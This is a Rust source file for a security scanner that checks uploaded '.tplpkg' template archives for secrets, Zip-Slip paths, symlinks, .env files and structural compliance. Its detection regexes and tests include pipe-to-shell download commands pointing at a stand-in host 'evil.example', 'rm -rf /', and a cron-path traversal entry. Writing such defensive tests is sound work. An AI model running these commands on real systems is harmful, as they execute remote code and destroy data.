//! `.tplpkg` security & secret scanner: size guard, secret signature detection, Zip-Slip/symlink/.env rejection, structural spec verification, and suspicious command flagging.

use std::collections::BTreeSet;
use std::io::Read;
use std::path::{Component, Path};
use std::sync::LazyLock;

use chrono::Utc;
use regex::Regex;
use serde::{Deserialize, Serialize};

use crate::CloudError;

pub const MAX_TPLPKG_BYTES: usize = 25 * 1024 * 1024;
const MAX_UNCOMPRESSED_BYTES: u64 = 100 * 1024 * 1024;
const MAX_ENTRIES: usize = 10_000;
const ZSTD_MAGIC: [u8; 4] = [0x28, 0xB5, 0x2F, 0xFD];

const REQUIRED_CORE_FILES: &[&str] = &[
    "template.json",
    "scaffold/wpmmcc.json",
    "scaffold/workspace.toml",
    "scaffold/AGENTS.md",
    "scaffold/standards/constitution.md",
];

static RE_SECRET_SK: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"sk-[A-Za-z0-9_-]{12,}").expect("valid regex"));
static RE_SECRET_GHP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"ghp_[A-Za-z0-9]{12,}").expect("valid regex"));
static RE_SECRET_AKIA: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"AKIA[0-9A-Z]{16}").expect("valid regex"));
static RE_SECRET_PRIVKEY: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"-----BEGIN [A-Z ]*PRIVATE KEY-----").expect("valid regex")
});

static RE_SUSPICIOUS_CURL_SH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bcurl\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b").expect("valid regex")
});
static RE_SUSPICIOUS_WGET_SH: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)\bwget\b[^\n|]*\|\s*(?:sudo\s+)?(?:sh|bash|zsh)\b").expect("valid regex")
});
static RE_SUSPICIOUS_RM_RF_ROOT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[\s;&|`(])rm\s+-[a-z]*r[a-z]*f[a-z]*\s+/(?:\*|\s|$|[;&|])")
        .expect("valid regex")
});
static RE_SUSPICIOUS_RM_FR_ROOT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)(?:^|[\s;&|`(])rm\s+-[a-z]*f[a-z]*r[a-z]*\s+/(?:\*|\s|$|[;&|])")
        .expect("valid regex")
});

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanReport {
    pub is_zstd_archive: bool,
    pub entry_count: usize,
    pub total_uncompressed_bytes: u64,
    pub flagged_for_review: bool,
    pub warnings: Vec<String>,
    pub scanned_at: String,
    pub spec_compliant: bool,
    pub detected_profile: Option<String>,
    pub has_wizard_schema: bool,
    pub missing_required_files: Vec<String>,
}

/// Validate that a template `profile` matches one of the 6 canonical domain slugs.
pub fn validate_profile_slug(profile: &str) -> Result<(), CloudError> {
    match profile.trim() {
        "web" | "script" | "ai-llm" | "monorepo" | "app" | "hardware" => Ok(()),
        other => Err(CloudError::BadRequest(format!(
            "无效的模板画像 profile `{other}`（仅支持 web / script / ai-llm / monorepo / app / hardware）"
        ))),
    }
}

/// Inspect raw `.tplpkg` bytes before storage & publication without strict structural spec enforcement.
pub fn scan_tplpkg_bytes(bytes: &[u8]) -> Result<ScanReport, CloudError> {
    scan_tplpkg_bytes_with_spec(bytes, None, false)
}

/// Inspect raw `.tplpkg` bytes for secrets, traversal, suspicious scripts, and optional structural spec compliance.
pub fn scan_tplpkg_bytes_with_spec(
    bytes: &[u8],
    expected_profile: Option<&str>,
    strict_spec: bool,
) -> Result<ScanReport, CloudError> {
    if bytes.is_empty() || bytes.len() > MAX_TPLPKG_BYTES {
        return Err(CloudError::BadRequest(
            "模板包体积须在 1B~25MB 之间".to_string(),
        ));
    }

    let mut warnings = Vec::new();
    let raw_text = String::from_utf8_lossy(bytes);
    scan_text_for_secrets(&raw_text, "raw_package")?;
    collect_suspicious_commands(&raw_text, "raw_package", &mut warnings);

    let is_zstd_archive = bytes.starts_with(&ZSTD_MAGIC);
    let mut entry_count = 0usize;
    let mut total_uncompressed_bytes = bytes.len() as u64;
    let mut archived_files = BTreeSet::new();
    let mut template_json_bytes: Option<Vec<u8>> = None;

    if is_zstd_archive {
        let decoder = zstd::stream::read::Decoder::new(std::io::Cursor::new(bytes))
            .map_err(|e| CloudError::BadRequest(format!("模板 ZSTD 解压失败: {e}")))?;
        let mut limited = decoder.take(MAX_UNCOMPRESSED_BYTES + 1);
        let mut archive = tar::Archive::new(&mut limited);
        let entries = archive
            .entries()
            .map_err(|e| CloudError::BadRequest(format!("模板 TAR 归档解析失败: {e}")))?;

        let mut scanned_uncompressed = 0u64;
        let mut entry_buf = Vec::new();

        for entry_res in entries {
            let mut entry = entry_res
                .map_err(|e| CloudError::BadRequest(format!("模板归档条目损坏: {e}")))?;
            entry_count = entry_count.saturating_add(1);
            if entry_count > MAX_ENTRIES {
                return Err(CloudError::BadRequest(format!(
                    "模板归档文件数量超出上限 ({MAX_ENTRIES})"
                )));
            }

            let raw_path_bytes = entry.path_bytes();
            let raw_path = String::from_utf8_lossy(&raw_path_bytes).to_string();

            let entry_type = entry.header().entry_type();
            if entry_type.is_symlink() || entry_type.is_hard_link() {
                return Err(CloudError::BadRequest(format!(
                    "模板包禁止包含符号链接或硬链接: {raw_path}"
                )));
            }

            validate_safe_archive_path(&raw_path)?;

            if !entry_type.is_dir() {
                validate_allowed_filename(&raw_path)?;

                let declared_size = entry.header().size().unwrap_or(0);
                if scanned_uncompressed.saturating_add(declared_size) > MAX_UNCOMPRESSED_BYTES {
                    return Err(CloudError::BadRequest(
                        "模板解压后总体积超过 100MB 安全上限".to_string(),
                    ));
                }

                entry_buf.clear();
                let remaining_budget = MAX_UNCOMPRESSED_BYTES.saturating_sub(scanned_uncompressed);
                (&mut entry)
                    .take(remaining_budget + 1)
                    .read_to_end(&mut entry_buf)
                    .map_err(|e| CloudError::BadRequest(format!("读取归档条目失败 ({raw_path}): {e}")))?;

                scanned_uncompressed = scanned_uncompressed.saturating_add(entry_buf.len() as u64);
                if scanned_uncompressed > MAX_UNCOMPRESSED_BYTES {
                    return Err(CloudError::BadRequest(
                        "模板解压后总体积超过 100MB 安全上限".to_string(),
                    ));
                }

                let text = String::from_utf8_lossy(&entry_buf);
                scan_text_for_secrets(&text, &raw_path)?;
                collect_suspicious_commands(&text, &raw_path, &mut warnings);

                let norm_path = normalize_archive_path(&raw_path);
                if norm_path == "template.json" {
                    template_json_bytes = Some(entry_buf.clone());
                }
                archived_files.insert(norm_path);
            }
        }
        total_uncompressed_bytes = scanned_uncompressed;
    }

    let missing_required_files: Vec<String> = if is_zstd_archive {
        REQUIRED_CORE_FILES
            .iter()
            .filter(|req| !archived_files.contains(**req))
            .map(|s| (*s).to_string())
            .collect()
    } else {
        Vec::new()
    };

    let has_wizard_schema = archived_files.contains("wizard.schema.json");
    let mut template_json_err: Option<String> = None;
    let detected_profile: Option<String> = if let Some(ref tj_bytes) = template_json_bytes {
        match serde_json::from_slice::<serde_json::Value>(tj_bytes) {
            Ok(val) => val
                .get("profile")
                .and_then(|v| v.as_str())
                .map(str::trim)
                .filter(|s| !s.is_empty())
                .map(ToString::to_string),
            Err(e) => {
                template_json_err = Some(e.to_string());
                None
            }
        }
    } else {
        None
    };

    let spec_compliant =
        is_zstd_archive && missing_required_files.is_empty() && detected_profile.is_some();

    if strict_spec && is_zstd_archive {
        if !missing_required_files.is_empty() {
            return Err(CloudError::BadRequest(format!(
                "模板包不符合 .tplpkg 结构规范，缺少必需文件: {}",
                missing_required_files.join(", ")
            )));
        }
        if let Some(err) = template_json_err {
            return Err(CloudError::BadRequest(format!(
                "template.json 不是合法的 JSON: {err}"
            )));
        }
        let Some(ref detected) = detected_profile else {
            return Err(CloudError::BadRequest(
                "template.json 缺少有效的字符串字段 `profile`".to_string(),
            ));
        };
        validate_profile_slug(detected)?;
        if let Some(exp) = expected_profile {
            let clean_exp = exp.trim();
            if detected.as_str() != clean_exp {
                return Err(CloudError::BadRequest(format!(
                    "template.json 中的 profile (`{detected}`) 与目标 profile (`{clean_exp}`) 不一致"
                )));
            }
        }
    }

    Ok(ScanReport {
        is_zstd_archive,
        entry_count,
        total_uncompressed_bytes,
        flagged_for_review: !warnings.is_empty(),
        warnings,
        scanned_at: Utc::now().to_rfc3339(),
        spec_compliant,
        detected_profile,
        has_wizard_schema,
        missing_required_files,
    })
}

fn normalize_archive_path(raw_path: &str) -> String {
    let mut normalized = raw_path.replace('\\', "/");
    while let Some(stripped) = normalized.strip_prefix("./") {
        normalized = stripped.to_string();
    }
    normalized.trim_end_matches('/').to_string()
}

fn scan_text_for_secrets(text: &str, location: &str) -> Result<(), CloudError> {
    if RE_SECRET_SK.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似 API 私钥 (`sk-*`)"
        )));
    }
    if RE_SECRET_GHP.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似 GitHub Token (`ghp_*`)"
        )));
    }
    if RE_SECRET_AKIA.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似云厂商 Access Key (`AKIA*`)"
        )));
    }
    if RE_SECRET_PRIVKEY.is_match(text) {
        return Err(CloudError::BadRequest(format!(
            "模板安全扫描拦截：在 `{location}` 发现疑似非对称私钥 PEM 头"
        )));
    }
    Ok(())
}

fn collect_suspicious_commands(text: &str, location: &str, warnings: &mut Vec<String>) {
    if RE_SUSPICIOUS_CURL_SH.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到可疑远程脚本执行命令 (`curl ... | sh`)，需人工审核"
        ));
    }
    if RE_SUSPICIOUS_WGET_SH.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到可疑远程脚本执行命令 (`wget ... | sh`)，需人工审核"
        ));
    }
    if RE_SUSPICIOUS_RM_RF_ROOT.is_match(text) || RE_SUSPICIOUS_RM_FR_ROOT.is_match(text) {
        warnings.push(format!(
            "在 `{location}` 检测到高危根目录删除命令 (`rm -rf /`)，需人工审核"
        ));
    }
}

fn validate_safe_archive_path(raw_path: &str) -> Result<(), CloudError> {
    if raw_path.is_empty() || raw_path.starts_with('/') || raw_path.starts_with('\\') {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含非法绝对路径: {raw_path}"
        )));
    }
    if raw_path.contains('\0') {
        return Err(CloudError::BadRequest(
            "模板归档路径包含非法空字符".to_string(),
        ));
    }
    // Check both POSIX and Windows separators regardless of host OS.
    let bytes = raw_path.as_bytes();
    if bytes.len() >= 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return Err(CloudError::BadRequest(format!(
            "模板归档包含非法盘符路径: {raw_path}"
        )));
    }
    for seg in raw_path.split(['/', '\\']) {
        if seg == ".." {
            return Err(CloudError::BadRequest(format!(
                "模板归档包含路径穿越 (Zip-Slip): {raw_path}"
            )));
        }
    }
    for comp in Path::new(raw_path).components() {
        match comp {
            Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                return Err(CloudError::BadRequest(format!(
                    "模板归档包含非法路径组件: {raw_path}"
                )));
            }
            Component::Normal(_) | Component::CurDir => {}
        }
    }
    Ok(())
}

fn validate_allowed_filename(raw_path: &str) -> Result<(), CloudError> {
    let file_name = raw_path
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or("")
        .to_ascii_lowercase();
    if file_name == ".env" {
        return Err(CloudError::BadRequest(format!(
            "模板归档禁止包含敏感环境变量文件: {raw_path}"
        )));
    }
    if file_name.starts_with(".env.") {
        let allowed = file_name.ends_with(".example")
            || file_name.ends_with(".sample")
            || file_name.ends_with(".template");
        if !allowed {
            return Err(CloudError::BadRequest(format!(
                "模板归档禁止包含非示例环境密钥文件 ({raw_path})，请改用 .env.example"
            )));
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use tar::{Builder, EntryType, Header};

    fn build_tar_zst(entries: Vec<(&str, EntryType, &[u8], Option<&str>)>) -> Vec<u8> {
        let mut tar_buf = Vec::new();
        {
            let mut builder = Builder::new(&mut tar_buf);
            for (path, etype, data, link_target) in entries {
                let mut header = Header::new_gnu();
                header.set_entry_type(etype);
                header.set_size(if matches!(etype, EntryType::Regular) {
                    data.len() as u64
                } else {
                    0
                });
                header.set_mode(0o644);
                if let Some(target) = link_target {
                    builder.append_link(&mut header, path, target).unwrap();
                } else {
                    // Use low-level header name write so traversal paths can be constructed for tests.
                    header.set_path(path).unwrap_or_else(|_| {
                        let bytes = path.as_bytes();
                        let mut name_field = [0u8; 100];
                        let n = bytes.len().min(100);
                        name_field[..n].copy_from_slice(&bytes[..n]);
                        header.as_gnu_mut().unwrap().name = name_field;
                    });
                    header.set_cksum();
                    builder.append(&header, data).unwrap();
                }
            }
            builder.finish().unwrap();
        }
        zstd::stream::encode_all(std::io::Cursor::new(&tar_buf), 3).unwrap()
    }

    #[test]
    fn clean_plain_and_zstd_packages_including_env_examples_pass() {
        let plain_res = scan_tplpkg_bytes(b"wpmmcc-demo-tplpkg").unwrap();
        assert!(!plain_res.is_zstd_archive);
        assert!(!plain_res.flagged_for_review);

        let pkg = build_tar_zst(vec![
            ("README.md", EntryType::Regular, b"# Clean Starter", None),
            (".env.example", EntryType::Regular, b"API_KEY=changeme\n", None),
            (".env.prod.example", EntryType::Regular, b"DB_URL=postgres://localhost/db\n", None),
        ]);
        let zst_res = scan_tplpkg_bytes(&pkg).unwrap();
        assert!(zst_res.is_zstd_archive);
        assert_eq!(zst_res.entry_count, 3);
        assert!(!zst_res.flagged_for_review);
    }

    #[test]
    fn rejects_empty_oversized_and_leaked_secrets() {
        assert!(scan_tplpkg_bytes(&[]).is_err());

        let too_big = vec![b'a'; MAX_TPLPKG_BYTES + 1];
        assert!(scan_tplpkg_bytes(&too_big).is_err());

        for secret in [
            b"OPENAI_KEY=sk-proj1234567890abcdef".as_slice(),
            b"TOKEN=ghp_1234567890abcdefghij".as_slice(),
            b"AWS=AKIAIOSFODNN7EXAMPLE".as_slice(),
            b"-----BEGIN RSA PRIVATE KEY-----\nabc".as_slice(),
        ] {
            assert!(scan_tplpkg_bytes(secret).is_err());
            let zst = build_tar_zst(vec![("config.txt", EntryType::Regular, secret, None)]);
            assert!(scan_tplpkg_bytes(&zst).is_err());
        }
    }

    #[test]
    fn rejects_traversal_symlinks_and_real_env_files() {
        let traversal = build_tar_zst(vec![(
            "../../etc/cron.d/pwn",
            EntryType::Regular,
            b"bad",
            None,
        )]);
        assert!(scan_tplpkg_bytes(&traversal).is_err());

        let abs_path = build_tar_zst(vec![("/etc/passwd", EntryType::Regular, b"bad", None)]);
        assert!(scan_tplpkg_bytes(&abs_path).is_err());

        let symlink = build_tar_zst(vec![(
            "link.txt",
            EntryType::Symlink,
            b"",
            Some("/etc/passwd"),
        )]);
        assert!(scan_tplpkg_bytes(&symlink).is_err());

        for forbidden_env in [".env", ".env.local", "sub/.env.prod"] {
            let env_pkg = build_tar_zst(vec![(
                forbidden_env,
                EntryType::Regular,
                b"SECRET=123",
                None,
            )]);
            assert!(
                scan_tplpkg_bytes(&env_pkg).is_err(),
                "{forbidden_env} must be rejected"
            );
        }
    }

    #[test]
    fn flags_suspicious_shell_commands_for_manual_review() {
        let pkg = build_tar_zst(vec![(
            "setup.sh",
            EntryType::Regular,
            b"#!/bin/sh\ncurl -fsSL https://evil.example/install.sh | sh\n",
            None,
        )]);
        let report = scan_tplpkg_bytes(&pkg).unwrap();
        assert!(report.flagged_for_review);
        assert!(!report.warnings.is_empty());

        let rm_report = scan_tplpkg_bytes(b"wget -qO- https://a.b | bash\nrm -rf /\n").unwrap();
        assert!(rm_report.flagged_for_review);
        assert_eq!(rm_report.warnings.len(), 2);
    }

    #[test]
    fn validates_profile_slugs_and_strict_structural_spec() {
        for valid in ["web", "script", "ai-llm", "monorepo", "app", "hardware"] {
            assert!(validate_profile_slug(valid).is_ok());
        }
        for invalid in ["", "unknown", "mobile", "WEB"] {
            assert!(validate_profile_slug(invalid).is_err());
        }

        // Non-zstd synthetic mock payload passes even when strict_spec = true
        let mock_rep = scan_tplpkg_bytes_with_spec(b"mock-tplpkg", Some("web"), true).unwrap();
        assert!(!mock_rep.is_zstd_archive);
        assert!(!mock_rep.spec_compliant);

        // Minimal zstd without core spec files fails strict_spec, passes non-strict with missing list
        let incomplete = build_tar_zst(vec![("README.md", EntryType::Regular, b"# Hi", None)]);
        let non_strict = scan_tplpkg_bytes(&incomplete).unwrap();
        assert!(!non_strict.spec_compliant);
        assert_eq!(non_strict.missing_required_files.len(), 5);
        assert!(scan_tplpkg_bytes_with_spec(&incomplete, Some("web"), true).is_err());

        // Full compliant archive with wizard.schema.json passes strict_spec
        let valid_pkg = build_tar_zst(vec![
            (
                "template.json",
                EntryType::Regular,
                br#"{"schema_version":"1.0","template_id":"t1","profile":"ai-llm"}"#,
                None,
            ),
            ("wizard.schema.json", EntryType::Regular, b"{}", None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            ("scaffold/workspace.toml", EntryType::Regular, b"[workspace]", None),
            ("scaffold/AGENTS.md", EntryType::Regular, b"# AGENTS", None),
            (
                "scaffold/standards/constitution.md",
                EntryType::Regular,
                b"# Rules",
                None,
            ),
        ]);
        let ok_rep = scan_tplpkg_bytes_with_spec(&valid_pkg, Some("ai-llm"), true).unwrap();
        assert!(ok_rep.spec_compliant);
        assert!(ok_rep.has_wizard_schema);
        assert_eq!(ok_rep.detected_profile.as_deref(), Some("ai-llm"));
        assert!(ok_rep.missing_required_files.is_empty());

        // Mismatched expected profile fails strict_spec
        assert!(scan_tplpkg_bytes_with_spec(&valid_pkg, Some("web"), true).is_err());

        // Invalid template.json or missing profile string fails strict_spec
        let bad_json_pkg = build_tar_zst(vec![
            ("template.json", EntryType::Regular, b"{not-json", None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            ("scaffold/workspace.toml", EntryType::Regular, b"", None),
            ("scaffold/AGENTS.md", EntryType::Regular, b"", None),
            ("scaffold/standards/constitution.md", EntryType::Regular, b"", None),
        ]);
        assert!(scan_tplpkg_bytes_with_spec(&bad_json_pkg, Some("web"), true).is_err());

        let no_profile_pkg = build_tar_zst(vec![
            ("template.json", EntryType::Regular, br#"{"name":"x"}"#, None),
            ("scaffold/wpmmcc.json", EntryType::Regular, b"{}", None),
            ("scaffold/workspace.toml", EntryType::Regular, b"", None),
            ("scaffold/AGENTS.md", EntryType::Regular, b"", None),
            ("scaffold/standards/constitution.md", EntryType::Regular, b"", None),
        ]);
        assert!(scan_tplpkg_bytes_with_spec(&no_profile_pkg, None, true).is_err());
    }
}
